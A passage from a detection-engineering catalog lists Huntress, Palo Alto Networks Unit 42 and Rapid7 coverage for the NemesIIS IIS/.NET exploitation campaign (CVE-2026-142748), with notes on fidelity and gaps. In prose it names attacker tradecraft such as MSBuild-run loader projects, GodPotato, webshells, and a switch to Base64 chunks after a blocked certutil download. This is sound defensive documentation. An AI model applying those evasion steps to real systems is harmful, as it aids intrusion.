- **Logic:** Huntress Ransomware Canaries fired when `MSBuild.exe` ran the Sorry loader's project files (Update #8). Huntress Managed AV detects all Defender signatures that Microsoft shared in its 2026-12-11 blog, plus SharePoint compromise activity, cryptominers, webshells, command-line execution and GodPotato (Update #7). Akamai, Cloudflare and Microsoft (Azure WAF custom rules) have WAF rules for known exploitation patterns, and Microsoft suggests an Azure Front Door custom WAF rule as interim cover; Huntress calls these temporary cover, not a patch. Corelight's detections and Akamai's rule use the same Unicode characters as [D-01](#d-01-nemesiis-exploit-request-in-iis-or-proxy-logs).
- **Fidelity:** not stated.
- **Known false positives:** none reported.
- **Gaps and evasions:** Huntress lists no signature names; WAF coverage depends on the request reaching the WAF (Huntress saw payloads over both HTTPS and plain HTTP).
- **Clusters:** [C-01](clusters/C-01-sorry-loader-kit.md) (Ransomware Canaries)
- **CVE:** CVE-2026-142748

### D-15: Palo Alto Networks product coverage named by Unit 42

- **Origin:** vendor-described logic
- **Sources:** [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (Palo Alto Networks Product Protections; signature 97885 since the original publication, 98005 and the Cortex XDR content update added on 2026-12-11)
- **Rule text:** none published; signature and content logic are not given.
- **Log source, fields and prerequisites:** the named products.
- **Logic:** Next-Generation Firewall with Advanced Threat Prevention: Threat Prevention signatures 97885 and 98005, which Unit 42 says can help block CVE-2026-142748 and CVE-2026-105519 (it does not say which signature covers which CVE; Threat Vault entries [97885](https://threatvault.paloaltonetworks.com/?query=97885) and [98005](https://threatvault.paloaltonetworks.com/?query=98005), not processed). Advanced URL Filtering, Advanced DNS Security and Advanced IP Defense flag known domains, IPs and URLs of this activity. Cortex XDR and XSIAM: out-of-the-box behavioural protections, which Unit 42 says blocked the attack chain in several observed attempts, and a NemesIIS content update covering exploitation and post-exploitation (content update 2540-44631, Windows agent 9.1-CE and 9.2 or later). Cortex Xpanse: the Microsoft IIS Web Server Attack Surface Rule for exposed IIS servers. Cortex Cloud: graph queries and attack-path detection linking vulnerable, exposed VMs to the data they can reach (Figures 7 to 9, image-read).
- **Fidelity:** not stated: Unit 42 says properly configured Cortex XDR and XSIAM deployments "prevented the attack chain" with out-of-the-box behavioural protections in several observed in-the-wild exploitation attempts; that is a field claim without counts, not a validation result, and no validation is described for the signatures or the content update.
- **Known false positives:** none reported.
- **Gaps and evasions:** signature names and logic are not published. Unit 42 saw attackers fall back to Base64 chunks written through the command channel after a `certutil` download was blocked, so a blocked step does not end an intrusion. Inspecting exploit requests sent over HTTPS needs TLS decryption on the firewall (our note).
- **Clusters:** none
- **CVE:** CVE-2026-142748 (the signatures also cover CVE-2026-105519, per Unit 42)

### D-22: Rapid7 product coverage named by Rapid7

- **Origin:** vendor-described logic
- **Sources:** [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/) (Rapid7 customers; Intelligence Hub, InsightIDR and MDR coverage added in the 2026-12-09 updates)
- **Rule text:** none published; rule logic is not given, and the Suricata and Sigma rules are available only to Intelligence Hub customers.
- **Log source, fields and prerequisites:** the named products; Rapid7 recommends the Insight Agent on all applicable hosts for process visibility.
- **Logic:** InsightIDR and Managed Detection and Response rules that Rapid7 says are deployed and alerting on exploitation-related activity: "Webshell - Discovery and User Enumeration", "Webshell - Commands Launched by Webserver" and "Webshell - IIS Spawns CMD For Reconnaissance" (by their names, web-server processes starting command shells and discovery commands, as in [D-02](#d-02-iis-worker-starts-compiler-pairs-exploit-checks-and-discovery-commands), our reading). Intelligence Hub: Suricata and Sigma rules for CVE-2026-142748. Exposure Command, Vulnerability Management and Nexpose: authenticated vulnerability checks in the 2026-12-08 content release.
- **Fidelity:** not stated: Rapid7 says the rules are "deployed and alerting", a field claim without counts, not a validation result.
- **Known false positives:** none reported.
- **Gaps and evasions:** rule logic is not published. Payloads that run entirely inside `w3wp.exe` start no command shell (see [D-02](#d-02-iis-worker-starts-compiler-pairs-exploit-checks-and-discovery-commands)).
- **Clusters:** none
- **CVE:** CVE-2026-142748
